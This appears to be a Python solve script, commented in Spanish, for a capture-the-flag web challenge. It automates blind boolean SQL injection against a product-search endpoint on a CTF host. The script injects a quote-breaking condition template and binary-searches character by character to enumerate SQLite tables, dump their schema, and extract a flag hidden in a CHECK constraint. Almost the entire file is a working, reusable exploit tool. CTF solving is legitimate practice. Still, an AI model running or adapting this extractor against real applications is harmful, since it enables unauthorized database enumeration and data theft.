#!/usr/bin/env python3
"""Tropical Hunters — Pulperia Dona Ana (CTFd #2, Web 200).

SQLi booleana cegada contra GET /api/productos/buscar?q=.

El buscador interpola `q` dentro del WHERE sin parametrizar:

    SELECT ... FROM productos WHERE nombre LIKE '%<q>%' OR descripcion LIKE '%<q>%'

Plantilla de oracle:

    q = ' AND (<cond>) AND '1

    <cond> verdadera -> 19 filas (status ok, data no vacio)
    <cond> falsa     -> 0 filas  (status ok, data [])

La flag NO esta en ninguna fila: esta en el DDL de sqlite_master, dentro de
una CONSTRAINT CHECK de la tabla cuaderno_de_fiados (la pista del enunciado:
"no esta en ninguna linea del cuaderno, sino en como Dona Ana lo armó").

Solo stdlib: urllib, json, argparse, re.

Uso:
    python3 solve.py              # extrae la flag completa y la imprime
    python3 solve.py tables       # enumera el nombre de cada tabla
    python3 solve.py ddl 1        # imprime el DDL completo de la tabla i
    python3 solve.py cond EXPR    # prueba una condicion SQL y dice true/false

Ejemplos de cond:
    "1=1"
    "(SELECT count(*) FROM sqlite_master WHERE type='table')>1"
    "(SELECT sql FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 1) LIKE 'CREATE TABLE cuaderno%'"
"""

import argparse
import json
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://chals.tropicalhunters.com:9012"
SEARCH = "/api/productos/buscar"
TIMEOUT = 20


def query(sql_cond: str) -> int:
    """Devuelve cuantas filas devuelve el oracle para `sql_cond`."""
    q = "' AND (" + sql_cond + ") AND '1"
    url = BASE + SEARCH + "?" + urllib.parse.urlencode({"q": q})
    with urllib.request.urlopen(url, timeout=TIMEOUT) as resp:
        body = json.loads(resp.read().decode("utf-8", "replace"))
    if "error" in body:
        raise RuntimeError("backend devolvio error: %r" % body["error"])
    data = body.get("data")
    if not isinstance(data, list):
        raise RuntimeError("respuesta inesperada: %r" % body)
    return len(data)


def cond(sql_cond: str) -> bool:
    return query(sql_cond) > 0


def count_rows(sql: str) -> int:
    """Cuenta filas de un subselect via binaria sobre el conteo."""
    lo, hi = 0, 400
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if cond("(SELECT count(*) FROM (%s))>=%d" % (sql, mid)):
            lo = mid
        else:
            hi = mid - 1
    return lo


def extract_str(sql_expr: str, max_len: int = 2000) -> str:
    """Extrae un texto completo via binaria sobre unicode(substr(...))."""
    # primero la longitud
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if cond("length((%s))>=%d" % (sql_expr, mid)):
            lo = mid
        else:
            hi = mid - 1
    length = lo
    out = []
    for i in range(1, length + 1):
        lo, hi = 32, 0x10FFFF
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if cond("unicode(substr((%s),%d,1))>=%d" % (sql_expr, i, mid)):
                lo = mid
            else:
                hi = mid - 1
        if lo == 0:
            break
        out.append(chr(lo))
        if i % 25 == 0:
            print("  ...%d/%d" % (i, length), file=sys.stderr, flush=True)
    return "".join(out)


def list_tables() -> list:
    n = count_rows("SELECT name FROM sqlite_master WHERE type='table'")
    names = []
    for i in range(n):
        names.append(
            extract_str(
                "SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET %d"
                % i,
                max_len=64,
            )
        )
    return names


def get_ddl(index: int) -> str:
    return extract_str(
        "SELECT sql FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET %d" % index
    )


def extract_flag() -> str:
    tables = list_tables()
    print("[*] tablas: %r" % tables, file=sys.stderr)
    for i, name in enumerate(tables):
        ddl = get_ddl(i)
        print("[*] DDL[%d] (%s):\n%s" % (i, name, ddl), file=sys.stderr)
        m = re.search(r"nota\s+TEXT\s+CHECK\s*\([^)]*?(TH\{[^}]+\})", ddl)
        if not m:
            m = re.search(r"(TH\{[^}]+\})", ddl)
        if m:
            return m.group(1)
    raise SystemExit("flag no encontrada en el DDL de ninguna tabla")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = ap.add_subparsers(dest="cmd")
    sub.add_parser("tables", help="enumera las tablas")
    p_ddl = sub.add_parser("ddl", help="imprime el DDL de la tabla i")
    p_ddl.add_argument("index", type=int)
    p_cond = sub.add_parser("cond", help="prueba una condicion SQL")
    p_cond.add_argument("expr")
    args = ap.parse_args()

    if args.cmd == "tables":
        for i, name in enumerate(list_tables()):
            print("TABLE[%d] = %s" % (i, name))
    elif args.cmd == "ddl":
        print(get_ddl(args.index))
    elif args.cmd == "cond":
        ok = cond(args.expr)
        print("true (%d filas)" % query(args.expr) if ok else "false (0 filas)")
    else:
        flag = extract_flag()
        print(flag)


if __name__ == "__main__":
    main()
